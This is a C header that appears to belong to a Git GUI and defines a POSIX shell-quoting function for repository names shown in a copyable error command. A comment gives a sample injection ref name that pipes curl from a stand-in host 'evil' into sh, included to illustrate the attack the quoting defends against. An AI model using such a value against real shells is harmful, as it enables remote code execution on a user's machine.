#pragma once
// The failing command shown in the error dialog (and copied by its Copy button) is meant to be pasted into a shell, so
// names from a repository (branches, tags, remotes, URLs) are quoted: a valid ref name like `x;curl${IFS}evil|sh`
// stays one argument. POSIX sh quoting (Git Bash); the app itself never runs these strings.
#include "core/types.h"
#include <string.h>

// `s` as one sh word: as is when it is non-empty and only has [A-Za-z0-9._/@+=:,%-], else in single quotes with each
// ' written as '\''. Returns `out`; "" when the quoted word doesn't fit (never a shortened word).
inline const char* sh_quote_arg(const char* s, char* out, u32 cap) {
    if (!out || !cap) return "";
    out[0] = 0;
    if (!s) s = "";
    bool plain = s[0] != 0;
    u64 need = 2;
    for (const char* p = s; *p; ++p) {
        const char c = *p;
        const bool safe = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || strchr("._/@+=:,%-", c);
        plain = plain && safe;
        need += c == '\'' ? 4 : 1;
    }
    if (plain) need = strlen(s);
    if (need + 1 > cap) return out;
    if (plain) {
        memcpy(out, s, (size_t)need + 1);
        return out;
    }
    u32 n = 0;
    out[n++] = '\'';
    for (const char* p = s; *p; ++p) {
        if (*p == '\'') {
            memcpy(out + n, "'\\''", 4);
            n += 4;
        } else {
            out[n++] = *p;
        }
    }
    out[n++] = '\'';
    out[n] = 0;
    return out;
}
